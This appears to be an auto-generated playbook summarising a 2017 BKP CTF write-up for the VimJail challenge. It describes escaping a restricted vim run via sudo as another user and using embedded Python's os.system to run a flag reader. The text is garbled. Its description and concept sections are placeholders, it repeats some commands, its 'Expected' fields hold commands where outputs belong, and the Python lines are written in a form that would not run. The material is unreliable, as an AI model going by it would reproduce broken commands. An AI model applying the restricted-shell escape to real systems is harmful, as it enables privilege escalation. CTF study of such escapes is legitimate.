# VimJail (pwn)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4824976FF55B433`
> Repository: p4-team/ctf
> Original path: 2017-02-25-bkp/vimjail/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-02-25-bkp/vimjail/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2017 02 25 Bkp
**Difficulty:** 

## Description

Public 2017 02 25 bkp write-up for VimJail (pwn).

## Concept

Public 2017 02 25 bkp write-up for VimJail (pwn).

## Objective

Reproduce the documented solution for VimJail (pwn) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** sudo -u secretuser rvim

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
python3 import os
python3 os.system("/home/ctfuser/flagReader /.flag")
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** sudo -u secretuser rvim -u ourvimrcfile

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** sudo -u secretuser rvim

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
python3 import os
python3 os.system("/home/ctfuser/flagReader /.flag")
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** sudo -u secretuser rvim -u ourvimrcfile

## Source

- Repository: `p4-team/ctf`
- Path: `2017-02-25-bkp/vimjail/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-02-25-bkp/vimjail/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
